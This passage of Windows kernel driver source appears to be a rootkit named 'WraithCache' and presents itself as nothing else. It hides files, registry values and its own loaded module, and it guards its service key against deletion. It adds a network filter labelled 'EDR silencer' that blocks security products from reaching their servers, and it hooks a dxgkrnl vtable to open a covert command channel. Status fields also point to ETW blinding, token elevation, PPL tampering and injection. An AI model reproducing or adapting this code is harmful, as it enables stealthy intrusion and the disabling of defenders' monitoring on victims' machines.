        return STATUS_SUCCESS;
    case RegNtPreQueryValueKey: {
        InterlockedIncrement(&g_cntQueryVal);
        PREG_QUERY_VALUE_KEY_INFORMATION info = (PREG_QUERY_VALUE_KEY_INFORMATION)arg2;
        if (info->ValueName && info->ValueName->Buffer) {
            WCHAR name[KM_MAX_CCH];
            ULONG n = info->ValueName->Length / sizeof(WCHAR);
            if (n >= KM_MAX_CCH) n = KM_MAX_CCH - 1;
            for (ULONG i = 0; i < n; i++) name[i] = info->ValueName->Buffer[i];
            name[n] = 0;
            if (KmListMatch(&KPOL->regValues, name)) return STATUS_OBJECT_NAME_NOT_FOUND;
        }
        return STATUS_SUCCESS;
    }
    case RegNtPreCreateKeyEx: {
        if (KPOL->selfProt) {
            KM_CREATE_KEY_EX* ci = (KM_CREATE_KEY_EX*)arg2;
            WCHAR nm[KM_MAX_CCH];
            BOOLEAN hit = FALSE;
            __try {
                if (ci && ci->ObjectAttributes && ci->ObjectAttributes->ObjectName &&
                    ci->ObjectAttributes->ObjectName->Buffer) {
                    ULONG n = ci->ObjectAttributes->ObjectName->Length / sizeof(WCHAR);
                    if (n >= KM_MAX_CCH) n = KM_MAX_CCH - 1;
                    for (ULONG i = 0; i < n; i++) nm[i] = ci->ObjectAttributes->ObjectName->Buffer[i];
                    nm[n] = 0;
                    hit = KmContainsI(nm, L"services\\wincache_km");
                }
            } __except (EXCEPTION_EXECUTE_HANDLER) { hit = FALSE; }
            if (hit) {
                InterlockedIncrement(&g_selfDenies);
                return STATUS_ACCESS_DENIED;
            }
        }
        return STATUS_SUCCESS;
    }
    case RegNtPreDeleteValueKey:
    case RegNtPreDeleteKey:
    case RegNtPreSetInformationKey:
    case RegNtPreRenameKey: {
        if (!KPOL->selfProt) return STATUS_SUCCESS;
        PVOID keyObj = NULL;
        if (cls == RegNtPreDeleteValueKey) keyObj = ((PREG_DELETE_VALUE_KEY_INFORMATION)arg2)->Object;
        else if (cls == RegNtPreDeleteKey) keyObj = ((PREG_DELETE_KEY_INFORMATION)arg2)->Object;
        else if (cls == RegNtPreSetInformationKey) keyObj = ((PREG_SET_INFORMATION_KEY_INFORMATION)arg2)->Object;
        else keyObj = ((PREG_RENAME_KEY_INFORMATION)arg2)->Object;
        WCHAR kp[KM_MAX_CCH];
        if (keyObj && KmGetKeyPath(keyObj, kp, KM_MAX_CCH) && KmContainsI(kp, L"\\services\\wincache_km")) {
            InterlockedIncrement(&g_selfDenies);
            return STATUS_ACCESS_DENIED;
        }
        return STATUS_SUCCESS;
    }
    default:
        return STATUS_SUCCESS;
    }
}

static VOID KmRegisterRegCallback(VOID)
{
    if (g_regCbOn) return;
    UNICODE_STRING altitude;
    RtlInitUnicodeString(&altitude, L"325000");
    NTSTATUS st = CmRegisterCallbackEx(KmRegCallback, &altitude, g_driver, NULL, &g_regCookie, NULL);
    if (NT_SUCCESS(st)) g_regCbOn = TRUE;
    else DbgPrint("[WCRK-KM] CmRegisterCallbackEx failed 0x%08X\n", st);
}

/* file (miniflt) */

static FLT_PREOP_CALLBACK_STATUS KmFltPreCreate(PFLT_CALLBACK_DATA Data,
    PCFLT_RELATED_OBJECTS FltObjects, PVOID* CompletionContext)
{
    UNREFERENCED_PARAMETER(FltObjects);
    UNREFERENCED_PARAMETER(CompletionContext);
    if (!KmPolicyEnabled() || !KPOL->deny) return FLT_PREOP_SUCCESS_NO_CALLBACK;
    if (Data->RequestorMode == KernelMode) return FLT_PREOP_SUCCESS_NO_CALLBACK;

    PFLT_FILE_NAME_INFORMATION ni = NULL;
    NTSTATUS st = FltGetFileNameInformation(Data,
        FLT_FILE_NAME_NORMALIZED | FLT_FILE_NAME_QUERY_DEFAULT, &ni);
    if (!NT_SUCCESS(st) || !ni) return FLT_PREOP_SUCCESS_NO_CALLBACK;

    WCHAR rel[KM_MAX_CCH];
    KmStripDrive(KmAfterVolume(ni->Name.Buffer), rel, KM_MAX_CCH);
    BOOLEAN hit = KmPathHidden(rel);
    FltReleaseFileNameInformation(ni);
    if (hit) {
        Data->IoStatus.Status = STATUS_OBJECT_NAME_NOT_FOUND;
        Data->IoStatus.Information = 0;
        return FLT_PREOP_COMPLETE;
    }
    return FLT_PREOP_SUCCESS_NO_CALLBACK;
}

static VOID KmEntryLayout(ULONG cls, ULONG* nameOff, ULONG* lenOff)
{
    switch (cls) {
    case FileDirectoryInformation:
        *nameOff = FIELD_OFFSET(FILE_DIRECTORY_INFORMATION, FileName);
        *lenOff = FIELD_OFFSET(FILE_DIRECTORY_INFORMATION, FileNameLength);
        break;
    case FileFullDirectoryInformation:
        *nameOff = FIELD_OFFSET(FILE_FULL_DIR_INFORMATION, FileName);
        *lenOff = FIELD_OFFSET(FILE_FULL_DIR_INFORMATION, FileNameLength);
        break;
    case FileBothDirectoryInformation:
        *nameOff = FIELD_OFFSET(FILE_BOTH_DIR_INFORMATION, FileName);
        *lenOff = FIELD_OFFSET(FILE_BOTH_DIR_INFORMATION, FileNameLength);
        break;
    case FileNamesInformation:
        *nameOff = FIELD_OFFSET(FILE_NAMES_INFORMATION, FileName);
        *lenOff = FIELD_OFFSET(FILE_NAMES_INFORMATION, FileNameLength);
        break;
    case FileIdFullDirectoryInformation:
        *nameOff = FIELD_OFFSET(FILE_ID_FULL_DIR_INFORMATION, FileName);
        *lenOff = FIELD_OFFSET(FILE_ID_FULL_DIR_INFORMATION, FileNameLength);
        break;
    case FileIdBothDirectoryInformation:
        *nameOff = FIELD_OFFSET(FILE_ID_BOTH_DIR_INFORMATION, FileName);
        *lenOff = FIELD_OFFSET(FILE_ID_BOTH_DIR_INFORMATION, FileNameLength);
        break;
    default:
        *nameOff = 0;
        *lenOff = 0;
        break;
    }
}

static FLT_POSTOP_CALLBACK_STATUS KmFltPostDir(PFLT_CALLBACK_DATA Data,
    PCFLT_RELATED_OBJECTS FltObjects, PVOID CompletionContext, FLT_POST_OPERATION_FLAGS Flags)
{
    UNREFERENCED_PARAMETER(FltObjects);
    UNREFERENCED_PARAMETER(CompletionContext);
    UNREFERENCED_PARAMETER(Flags);
    if (!KmPolicyEnabled()) return FLT_POSTOP_FINISHED_PROCESSING;
    if (Data->Iopb->MinorFunction != IRP_MN_QUERY_DIRECTORY) return FLT_POSTOP_FINISHED_PROCESSING;
    if (!NT_SUCCESS(Data->IoStatus.Status)) return FLT_POSTOP_FINISHED_PROCESSING;

    ULONG total = (ULONG)Data->IoStatus.Information;
    if (!total) return FLT_POSTOP_FINISHED_PROCESSING;

    ULONG cls = Data->Iopb->Parameters.DirectoryControl.QueryDirectory.FileInformationClass;
    ULONG nameOff = 0, lenOff = 0;
    KmEntryLayout(cls, &nameOff, &lenOff);
    if (!nameOff) return FLT_POSTOP_FINISHED_PROCESSING;

    PFLT_FILE_NAME_INFORMATION ni = NULL;
    NTSTATUS st = FltGetFileNameInformation(Data,
        FLT_FILE_NAME_NORMALIZED | FLT_FILE_NAME_QUERY_ALWAYS_ALLOW_CACHE_LOOKUP, &ni);
    if (!NT_SUCCESS(st) || !ni) return FLT_POSTOP_FINISHED_PROCESSING;

    WCHAR dirRel[KM_MAX_CCH];
    KmStripDrive(KmAfterVolume(ni->Name.Buffer), dirRel, KM_MAX_CCH);
    FltReleaseFileNameInformation(ni);

    PVOID base = Data->Iopb->Parameters.DirectoryControl.QueryDirectory.DirectoryBuffer;
    PVOID tmp = ExAllocatePool2(POOL_FLAG_NON_PAGED, total, 'kmrd');
    if (!tmp) return FLT_POSTOP_FINISHED_PROCESSING;

    ULONG dirLen = (ULONG)wcslen(dirRel);
    ULONG off = 0, outOff = 0, prevOut = MAXULONG;
    while (off < total) {
        PUCHAR cur = (PUCHAR)base + off;
        ULONG nextOff = *(ULONG*)cur;
        ULONG entrySize = nextOff ? nextOff : (total - off);
        if (entrySize < nameOff || off + entrySize > total) break;

        ULONG nameLen = *(ULONG*)(cur + lenOff);
        PWCHAR name = (PWCHAR)(cur + nameOff);
        WCHAR full[KM_MAX_CCH];
        ULONG fl = 0;
        for (ULONG i = 0; i < dirLen && fl + 1 < KM_MAX_CCH; i++) full[fl++] = dirRel[i];
        if (fl + 1 < KM_MAX_CCH) full[fl++] = L'\\';
        ULONG nchars = nameLen / sizeof(WCHAR);
        for (ULONG i = 0; i < nchars && fl + 1 < KM_MAX_CCH; i++) full[fl++] = name[i];
        full[fl] = 0;

        BOOLEAN hidden = KmPathHidden(full);
        if (!hidden) {
            PUCHAR dst = (PUCHAR)tmp + outOff;
            RtlCopyMemory(dst, cur, entrySize);
            if (prevOut != MAXULONG) {
                *(ULONG*)((PUCHAR)tmp + prevOut) = outOff - prevOut;
            }
            prevOut = outOff;
            outOff += entrySize;
        }
        off += entrySize;
    }
    if (prevOut != MAXULONG) *(ULONG*)((PUCHAR)tmp + prevOut) = 0;

    if (outOff != total) {
        if (outOff) RtlCopyMemory(base, tmp, outOff);
        Data->IoStatus.Information = outOff;
    }
    ExFreePoolWithTag(tmp, 'kmrd');
    return FLT_POSTOP_FINISHED_PROCESSING;
}

static NTSTATUS KmFltInstanceSetup(PCFLT_RELATED_OBJECTS FltObjects,
                                   FLT_INSTANCE_SETUP_FLAGS Flags,
                                   DEVICE_TYPE VolumeDeviceType,
                                   FLT_FILESYSTEM_TYPE VolumeFilesystemType)
{
    UNREFERENCED_PARAMETER(FltObjects);
    UNREFERENCED_PARAMETER(Flags);
    UNREFERENCED_PARAMETER(VolumeDeviceType);
    UNREFERENCED_PARAMETER(VolumeFilesystemType);
    return STATUS_SUCCESS;
}

static NTSTATUS KmFltUnload(FLT_FILTER_UNLOAD_FLAGS Flags)
{
    UNREFERENCED_PARAMETER(Flags);
    return STATUS_SUCCESS;
}

static const FLT_OPERATION_REGISTRATION g_fltOps[] = {
    { IRP_MJ_CREATE, 0, KmFltPreCreate, NULL },
    { IRP_MJ_DIRECTORY_CONTROL, 0, NULL, KmFltPostDir },
    { IRP_MJ_OPERATION_END_OF_QUEUE, 0, NULL, NULL }
};

static VOID KmStartFilter(VOID)
{
    FLT_REGISTRATION reg;
    RtlZeroMemory(&reg, sizeof(reg));
    reg.Size = sizeof(FLT_REGISTRATION);
    reg.Version = FLT_REGISTRATION_VERSION;
    reg.Flags = 0;
    reg.OperationRegistration = g_fltOps;
    reg.FilterUnloadCallback = KmFltUnload;
    reg.InstanceSetupCallback = KmFltInstanceSetup;

    NTSTATUS st = FltRegisterFilter(g_driver, &reg, &g_filter);
    if (!NT_SUCCESS(st)) {
        DbgPrint("[WCRK-KM] FltRegisterFilter failed 0x%08X\n", st);
        return;
    }
    st = FltStartFiltering(g_filter);
    if (!NT_SUCCESS(st)) {
        DbgPrint("[WCRK-KM] FltStartFiltering failed 0x%08X\n", st);
        FltUnregisterFilter(g_filter);
        g_filter = NULL;
        return;
    }
    g_filterOn = TRUE;
}

/* module hiding */

static PLIST_ENTRY KmLoadedModuleHead(VOID)
{
    PLIST_ENTRY a = (PLIST_ENTRY)&PsLoadedModuleList;
    if (KmIsKernelPtr(a->Flink) && MmIsAddressValid(a->Flink) && a->Flink->Blink == a) return a;
    PLIST_ENTRY b = (PLIST_ENTRY)(*(PVOID*)&PsLoadedModuleList);
    if (KmIsKernelPtr(b) && MmIsAddressValid(b) && KmIsKernelPtr(b->Flink) &&
        MmIsAddressValid(b->Flink) && b->Flink->Blink == b) return b;
    return NULL;
}

static VOID KmHideSelfModule(VOID)
{
    if (!g_driver) return;
    PLIST_ENTRY head = KmLoadedModuleHead();
    if (!head) return;
    for (PLIST_ENTRY cur = head->Flink; cur && cur != head; cur = cur->Flink) {
        PKLDR_ENTRY e = (PKLDR_ENTRY)cur;
        if (e->DllBase == g_driver->DriverStart) {
            RemoveEntryList(&e->InLoadOrderLinks);
            e->InLoadOrderLinks.Flink = &e->InLoadOrderLinks;
            e->InLoadOrderLinks.Blink = &e->InLoadOrderLinks;
            g_selfLdrLinks = &e->InLoadOrderLinks;
            DbgPrint("[WCRK-KM] driver unlinked from PsLoadedModuleList\n");
            return;
        }
    }
}

static VOID KmRestoreSelfModule(VOID)
{
    if (!g_selfLdrLinks) return;
    PLIST_ENTRY head = KmLoadedModuleHead();
    if (!head) return;
    InsertTailList(head, g_selfLdrLinks);
    g_selfLdrLinks = NULL;
}

/* device */

/* WFP EDR silencer (291154) */

static HANDLE g_wfpEngine = NULL;
static BOOLEAN g_wfpActive = FALSE;
static ULONG g_wfpErr = 0;
static ULONG g_wfpFilters = 0;
/* {7b1c5e0a-3d47-4b8e-9f61-2ac8d0e5f311} */
static const GUID g_wfpSubKey = { 0x7b1c5e0a, 0x3d47, 0x4b8e, { 0x9f, 0x61, 0x2a, 0xc8, 0xd0, 0xe5, 0xf3, 0x11 } };

/* DOS path -> ALE_APP_ID blob: UTF-16 NT path + NUL (same as
   FwpmGetAppIdFromFileName0 returns). */
static ULONG KmWfpAppId(const WCHAR* dosPath, UCHAR** outBuf)
{
    *outBuf = NULL;
    /* kernel ZwOpenFile needs an NT path: \??\C:\... */
    WCHAR ntp[260 + 8];
    ULONG plen = 0;
    ntp[plen++] = L'\\';
    ntp[plen++] = L'?';
    ntp[plen++] = L'?';
    ntp[plen++] = L'\\';
    for (ULONG i = 0; dosPath[i] && plen < ARRAYSIZE(ntp) - 1; i++) ntp[plen++] = dosPath[i];
    ntp[plen] = 0;
    UNICODE_STRING us;
    RtlInitUnicodeString(&us, ntp);
    OBJECT_ATTRIBUTES oa;
    InitializeObjectAttributes(&oa, &us, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    HANDLE h = NULL;
    IO_STATUS_BLOCK iosb;
    NTSTATUS st = ZwOpenFile(&h, GENERIC_READ | SYNCHRONIZE, &oa, &iosb,
                             FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                             FILE_SYNCHRONOUS_IO_NONALERT);
    if (!NT_SUCCESS(st)) { g_wfpErr = 0x200 | (st & 0xFF); return 0; }
    PFILE_OBJECT fo = NULL;
    st = ObReferenceObjectByHandle(h, 0, *IoFileObjectType, KernelMode, (PVOID*)&fo, NULL);
    ZwClose(h);
    if (!NT_SUCCESS(st) || !fo) { g_wfpErr = 0x300; return 0; }

    UCHAR* buf = ExAllocatePool2(POOL_FLAG_PAGED, 0x500, 'kmwf');
    if (!buf) { ObDereferenceObject(fo); g_wfpErr = 0x301; return 0; }
    POBJECT_NAME_INFORMATION ni = (POBJECT_NAME_INFORMATION)buf;
    ULONG len = 0;
    st = ObQueryNameString(fo, ni, 0x500, &len);
    ObDereferenceObject(fo);
    if (!NT_SUCCESS(st) || !ni->Name.Buffer || ni->Name.Length == 0 || ni->Name.Length > 0x480) {
        ExFreePoolWithTag(buf, 'kmwf');
        g_wfpErr = 0x302 | (st & 0xFF);
        return 0;
    }
    ULONG blen = ni->Name.Length + 2;
    UCHAR* out = ExAllocatePool2(POOL_FLAG_PAGED, blen, 'kmwa');
    if (!out) { ExFreePoolWithTag(buf, 'kmwf'); g_wfpErr = 0x303; return 0; }
    RtlCopyMemory(out, ni->Name.Buffer, ni->Name.Length);
    out[blen - 2] = 0;
    out[blen - 1] = 0;
    /* WFP matches ALE_APP_ID byte-wise; canonical form is all lower case */
    {
        WCHAR* w = (WCHAR*)out;
        for (ULONG i = 0; i < ni->Name.Length / 2; i++) {
            if (w[i] >= L'A' && w[i] <= L'Z') w[i] = (WCHAR)(w[i] + 32);
        }
    }
    ExFreePoolWithTag(buf, 'kmwf');
    *outBuf = out;
    return blen;
}

static ULONG KmWfpAddBlocker(const GUID* layer, FWP_BYTE_BLOB* app, ULONG port)
{
    FWPM_FILTER_CONDITION0 c[3];
    FWPM_FILTER0 f;
    RtlZeroMemory(c, sizeof(c));
    RtlZeroMemory(&f, sizeof(f));
    ULONG n = 0;
    c[n].fieldKey = FWPM_CONDITION_ALE_APP_ID;
    c[n].matchType = FWP_MATCH_EQUAL;
    c[n].conditionValue.type = FWP_BYTE_BLOB_TYPE;
    c[n].conditionValue.byteBlob = app;
    n++;
    c[n].fieldKey = FWPM_CONDITION_IP_REMOTE_PORT;
    c[n].matchType = FWP_MATCH_EQUAL;
    c[n].conditionValue.type = FWP_UINT16;
    c[n].conditionValue.uint16 = (UINT16)port;
    n++;
    c[n].fieldKey = FWPM_CONDITION_IP_PROTOCOL;
    c[n].matchType = FWP_MATCH_EQUAL;
    c[n].conditionValue.type = FWP_UINT8;
    c[n].conditionValue.uint8 = 6;          /* TCP */
    n++;
    f.displayData.name = L"WraithCache block";
    f.layerKey = *layer;
    f.subLayerKey = g_wfpSubKey;
    f.numFilterConditions = n;
    f.filterCondition = c;
    f.action.type = FWP_ACTION_BLOCK;
    f.weight.type = FWP_EMPTY;
    UINT64 id = 0;
    NTSTATUS st = FwpmFilterAdd0(g_wfpEngine, &f, NULL, &id);
    if (!NT_SUCCESS(st)) {
        g_wfpErr = 0x400 | (st & 0xFF);
        DbgPrint("[WCRK-KM] wfp filter add fail 0x%08X\n", st);
        return 0;
    }
    return 1;
}

static BOOLEAN KmWfpInstall(VOID)
{
    FWPM_SESSION0 session;
    RtlZeroMemory(&session, sizeof(session));
    session.flags = FWPM_SESSION_FLAG_DYNAMIC;
    session.kernelMode = TRUE;
    NTSTATUS st = FwpmEngineOpen0(NULL, RPC_C_AUTHN_WINNT, NULL, &session, &g_wfpEngine);
    if (!NT_SUCCESS(st)) {
        g_wfpEngine = NULL;
        g_wfpErr = 0x100 | (st & 0xFF);
        DbgPrint("[WCRK-KM] FwpmEngineOpen0 fail 0x%08X\n", st);
        return FALSE;
    }
    FWPM_SUBLAYER0 sl;
    RtlZeroMemory(&sl, sizeof(sl));
    sl.subLayerKey = g_wfpSubKey;
    sl.displayData.name = L"WraithCache";
    sl.weight = 0x8000;
    st = FwpmSubLayerAdd0(g_wfpEngine, &sl, NULL);
    if (!NT_SUCCESS(st)) DbgPrint("[WCRK-KM] FwpmSubLayerAdd0 0x%08X (continuing)\n", st);

    ULONG port = KPOL->wfpPort ? KPOL->wfpPort : 443;
    ULONG added = 0;
    for (ULONG i = 0; i < KPOL->wfpApps.count && i < 8; i++) {
        UCHAR* bytes = NULL;
        ULONG blen = KmWfpAppId(KPOL->wfpApps.item[i], &bytes);
        if (!blen) { DbgPrint("[WCRK-KM] wfp app id fail: %ws\n", KPOL->wfpApps.item[i]); continue; }
        FWP_BYTE_BLOB blob;
        blob.size = blen;
        blob.data = bytes;
        added += KmWfpAddBlocker(&FWPM_LAYER_ALE_AUTH_CONNECT_V4, &blob, port);
        added += KmWfpAddBlocker(&FWPM_LAYER_ALE_AUTH_CONNECT_V6, &blob, port);
        ExFreePoolWithTag(bytes, 'kmwa');
    }
    if (added == 0) {
        FwpmEngineClose0(g_wfpEngine);
        g_wfpEngine = NULL;
        return FALSE;
    }
    g_wfpFilters = added;
    g_wfpActive = TRUE;
    g_wfpErr = 0;
    DbgPrint("[WCRK-KM] wfp block installed filters=%lu port=%lu\n", added, port);
    return TRUE;
}

static VOID KmWfpUninstall(VOID)
{
    if (g_wfpEngine) { FwpmEngineClose0(g_wfpEngine); g_wfpEngine = NULL; }
    g_wfpActive = FALSE;
    g_wfpFilters = 0;
}

/* syscall comms (dxgkrnl vtable, 293871) */

#define KM_COMM_MAGIC 0x4D4D4F434B435257ULL   /* "WRCKCOMM" */

typedef struct _KM_TRAP_PART {
    UCHAR pad0[0x28];
    UCHAR PreviousMode;                   /* _KTRAP_FRAME +0x28 */
    UCHAR pad1[0x180 - 0x29];
    ULONG64 Rsp;                          /* _KTRAP_FRAME +0x180 */
} KM_TRAP_PART, *PKM_TRAP_PART;

typedef struct _KM_COMM_IO {
    ULONG cmd;                            /* 0 status, 1 reload+apply,
                                             2 read (data: KM_READ_REQ in,
                                             KM_READ_IO out), 3 handle
                                             (data: KM_HANDLE_REQ in,
                                             KM_HANDLE_IO out) */
    ULONG result;
    UCHAR data[2048];
} KM_COMM_IO;

static VOID KmFillStatus(KM_STATUS* s);
static VOID KmCommExtra(ULONG cmd, KM_COMM_IO* io);

static PVOID g_commOuter = NULL;
static PVOID g_commInner = NULL;
static PVOID g_commOrigVt = NULL;
static PVOID g_commClone = NULL;
static volatile LONG g_commHooked = 0;
static volatile LONG g_commCalls = 0;
static volatile ULONG g_commErr = 0;
static volatile ULONG g_commDbg = 0;
static volatile ULONG g_commInstPid = 0, g_commInstHandle = 0;

static BOOLEAN KmModuleContains(PVOID addr)
{
    PLIST_ENTRY head = KmLoadedModuleHead();
    if (!head) return FALSE;
    for (PLIST_ENTRY cur = head->Flink; cur && cur != head; cur = cur->Flink) {
        PKLDR_ENTRY e = (PKLDR_ENTRY)cur;
        if (!e->DllBase || !e->SizeOfImage) continue;
        if ((PUCHAR)addr >= (PUCHAR)e->DllBase && (PUCHAR)addr < (PUCHAR)e->DllBase + e->SizeOfImage)
            return TRUE;
    }
    return FALSE;
}

/* Called by dxgkrnl!NtValidateCompositionSurfaceHandle through the swapped
   vtable slot.  Returns 1 for any normal caller (surface valid), 0 for ours
   (syscall fails with an error status after the command ran). */
static ULONG KmCommHook(PVOID obj)
{
    UNREFERENCED_PARAMETER(obj);
    InterlockedIncrement(&g_commCalls);
    PKM_TRAP_PART tf = NULL;
    __try { tf = *(PKM_TRAP_PART*)((PUCHAR)KeGetCurrentThread() + 0x90); } __except (1) { tf = NULL; }
    if (!tf) { InterlockedOr(&g_commDbg, 0x1UL); return 1; }
    if (tf->PreviousMode != UserMode) { InterlockedOr(&g_commDbg, 0x10UL); return 1; }
    ULONG_PTR sp = (ULONG_PTR)tf->Rsp;
    if (sp == 0) { InterlockedOr(&g_commDbg, 0x100UL); return 1; }
    ULONG64 a5 = 0, a6 = 0;
    __try {
        ProbeForRead((PVOID)(sp + 0x28), 16, sizeof(ULONG));
        a5 = *(volatile ULONG64*)(sp + 0x28);
        a6 = *(volatile ULONG64*)(sp + 0x30);
    } __except (1) { InterlockedOr(&g_commDbg, 0x1000UL); return 1; }
    if (a5 != KM_COMM_MAGIC) { InterlockedOr(&g_commDbg, 0x10000UL); return 1; }
    if (a6 == 0) { InterlockedOr(&g_commDbg, 0x100000UL); }
    if (a6 != 0) {
        KM_COMM_IO* io = (KM_COMM_IO*)(ULONG_PTR)a6;
        KM_COMM_IO local;
        RtlZeroMemory(&local, sizeof(local));
        __try {
            ProbeForRead(io, sizeof(KM_COMM_IO), 1);
            local.cmd = io->cmd;
            if (local.cmd == 0) {
                KmFillStatus((KM_STATUS*)local.data);
            } else if (local.cmd == 1) {
                KmReloadPolicy();
                KmApplyProcHiding();
            } else if (local.cmd == 2 || local.cmd == 3) {
                RtlCopyMemory(local.data, io->data, 16);
                KmCommExtra(local.cmd, &local);
            } else {
                local.result = 1;
            }
            ProbeForWrite(io, sizeof(KM_COMM_IO), 1);
            RtlCopyMemory(io, &local, sizeof(local));
        } __except (1) { InterlockedOr(&g_commDbg, 0x1000000UL); }
        InterlockedOr(&g_commDbg, 0x10000000UL);
    }
    return 0;
}

static BOOLEAN KmCommInstall(ULONG pid, ULONG hval)
{
    if (!pid || !hval) return FALSE;
    PEPROCESS proc = NULL;
    if (!NT_SUCCESS(PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)pid, &proc))) { g_commErr = 1; return FALSE; }
    KAPC_STATE apc;
    PVOID outer = NULL;
    NTSTATUS st;
    KeStackAttachProcess(proc, &apc);
    st = ObReferenceObjectByHandle((HANDLE)(ULONG_PTR)hval, 0, NULL, KernelMode, &outer, NULL);
    KeUnstackDetachProcess(&apc);
    ObDereferenceObject(proc);
    if (!NT_SUCCESS(st) || !outer) { g_commErr = 0x100 | (ULONG)(st & 0xFF); return FALSE; }

    PVOID inner = *(PVOID*)((PUCHAR)outer + 0x10);
    if (!inner || !KmIsKernelPtr(inner) || !MmIsAddressValid(inner)) { g_commErr = 2; return FALSE; }
    PVOID* vt = *(PVOID**)inner;
    if (!vt || !KmIsKernelPtr(vt) || !MmIsAddressValid(vt)) { g_commErr = 3; return FALSE; }
    PVOID fn0 = vt[0];
    if (!fn0 || !KmIsKernelPtr(fn0) || !KmModuleContains(fn0)) { g_commErr = 4; return FALSE; }

    PVOID* clone = (PVOID*)ExAllocatePool2(POOL_FLAG_NON_PAGED, 8 * sizeof(PVOID), 'kmvt');
    if (!clone) { g_commErr = 5; return FALSE; }
    for (ULONG i = 0; i < 8; i++) clone[i] = vt[i];
    clone[0] = (PVOID)KmCommHook;
    *(volatile PVOID*)inner = clone;
    g_commOuter = outer; g_commInner = inner; g_commOrigVt = vt; g_commClone = clone;
    g_commInstPid = pid; g_commInstHandle = hval;
    InterlockedExchange(&g_commHooked, 1);
    g_commErr = 0;
    DbgPrint("[WCRK-KM] comm hooked pid=%lu h=%lx inner=%p vt=%p fn0=%p\n", pid, hval, inner, vt, fn0);
    return TRUE;
}

static VOID KmCommUninstall(VOID)
{
    if (InterlockedCompareExchange(&g_commHooked, 0, 1) == 1 && g_commInner) {
        /* only restore if the object still points at our clone: the surface
           process may have exited and the memory been reused */
        if (MmIsAddressValid(g_commInner) && *(volatile PVOID*)g_commInner == g_commClone)
            *(volatile PVOID*)g_commInner = g_commOrigVt;
        if (g_commClone) ExFreePoolWithTag(g_commClone, 'kmvt');
    }
    g_commClone = NULL; g_commInner = NULL; g_commOrigVt = NULL;
    g_commInstPid = 0; g_commInstHandle = 0;
    if (g_commOuter) { ObDereferenceObject(g_commOuter); g_commOuter = NULL; }
}

static VOID KmFillStatus(KM_STATUS* s)
{
    RtlZeroMemory(s, sizeof(*s));
    KIRQL irql;
    KeAcquireSpinLock(&g_polLock, &irql);
    s->enabled = KPOL->enabled;
    s->deny = KPOL->deny;
    KeReleaseSpinLock(&g_polLock, irql);
    s->linksOff = g_apLinksOff;
    s->hiddenCount = g_hiddenCount;
    s->policyLoaded = (ULONG)g_polLoaded;
    s->filterOn = g_filterOn ? 1 : 0;
    s->regCallbackOn = g_regCbOn ? 1 : 0;
    s->objCbOn = g_objCbOn ? 1 : 0;
    s->cntEnumKey = (ULONG)g_cntEnumKey;
    s->cntEnumVal = (ULONG)g_cntEnumVal;
    s->cntQueryVal = (ULONG)g_cntQueryVal;
    s->lastErr = (ULONG)g_lastErr;
    KeAcquireSpinLock(&g_polLock, &irql);
    s->imgCount = KPOL->images.count;
    s->pathCount = KPOL->paths.count;
    s->regKeyCount = KPOL->regKeys.count;
    s->regValCount = KPOL->regValues.count;
    s->reloads = (ULONG)g_reloads;
    s->obStatus = g_obStatus;
    s->hiddenPid = (g_hiddenCount > 0) ? g_hidden[0].pid : 0;
    s->hiddenPid2 = (g_hiddenCount > 1) ? g_hidden[1].pid : 0;
    s->tWanted = g_tWanted; s->tFound = g_tFound; s->cntBypass = g_cntBypass;
    s->tN = g_tN;
    s->obCalls = (ULONG)g_obCalls; s->obMatched = (ULONG)g_obMatched;
    s->obStage = g_obStage; s->obLastPid = g_obLastPid;
    s->cidFound = g_cidTable ? 1 : 0; s->cidThHid = g_cidThHid;
    for (ULONG ti = 0; ti < 12; ti++) { s->tW[ti] = g_tW[ti]; s->tF[ti] = g_tF[ti]; }
    s->inReg = 0;
    RtlZeroMemory(s->img0, sizeof(s->img0));
    RtlZeroMemory(s->path0, sizeof(s->path0));
    if (KPOL->images.count) { ULONG n = 0; while (n < 31 && KPOL->images.item[0][n]) { s->img0[n] = KPOL->images.item[0][n]; n++; } }
    if (KPOL->paths.count) { ULONG n = 0; while (n < 79 && KPOL->paths.item[0][n]) { s->path0[n] = KPOL->paths.item[0][n]; n++; } }
    KeReleaseSpinLock(&g_polLock, irql);
    s->commHooked = (ULONG)g_commHooked;
    s->commCalls = (ULONG)g_commCalls;
    s->commDbg = g_commDbg;
    s->wfpOn = g_wfpActive ? 1 : 0;
    s->wfpErr = g_wfpErr;
    s->wfpFilters = g_wfpFilters;
    s->wfpAppCount = KPOL->wfpApps.count;
    s->devOn = (g_device != NULL) ? 1 : 0;
    s->blkProc = (ULONG)g_blkProcs;
    s->blkImg = (ULONG)g_blkImages;
    s->pplCount = g_pplN;
    s->pplOff = g_protOff;
    s->tokCount = g_tokN;
    s->tokOff = g_tokOff;
    s->injOk = (ULONG)g_injOk;
    s->injKern = (ULONG)g_injKern;
    s->elevDone = g_elevDone;
    s->elevOld = g_elevOld;
    s->elevNew = g_elevNew;
    s->privDone = g_privDone;
    s->privErr = g_privErr;
    s->injErr = (ULONG)g_injErr;
    s->injLdr = g_ldrLoadDll ? 1 : 0;
    s->blindOn = g_blindApplied ? 1 : 0;
    s->blindMask = (g_maskPtr && g_blindApplied) ? *g_maskPtr : 0;
    s->blindErr = g_blindErr;
    s->selfProt = g_selfApplied ? 1 : 0;
    s->selfDenies = (ULONG)g_selfDenies;
    s->etwOn = g_etwApplied ? 1 : 0;
    s->etwErr = g_etwErr;
    s->etwEn = g_etwEn;
    s->etwVar = (ULONGLONG)g_etwVar;
    s->etwEntry = g_etwEntry;
    s->etwGuid = g_etwGuid;
    s->etwHandle = (g_etwVar && MmIsAddressValid(g_etwVar)) ? *(ULONGLONG*)g_etwVar : 0;
}

typedef struct _KM_PPL_INFO { ULONG pid; ULONG ok; UCHAR prot; UCHAR sig; UCHAR sec; UCHAR rsv; } KM_PPL_INFO;
typedef struct _KM_AUX_INFO { ULONG status; ULONG count; ULONG found; ULONG rsv; UCHAR foundName[64]; } KM_AUX_INFO;

/* IOCTL_KM_READ: kernel-side read of a target address space (works on PPL
   processes that no handle can open). in = KM_READ_REQ, out = KM_READ_IO.
   addr == 0 => the target image base (also returned in base). */
/* IOCTL_KM_HANDLE: ZwOpenProcess from the IRP context (caller's thread) so the
   handle lands in the caller's own handle table; access 0 => PROCESS_ALL_ACCESS.
   in = KM_HANDLE_REQ {pid, access}, out = KM_HANDLE_IO {st, handle} */
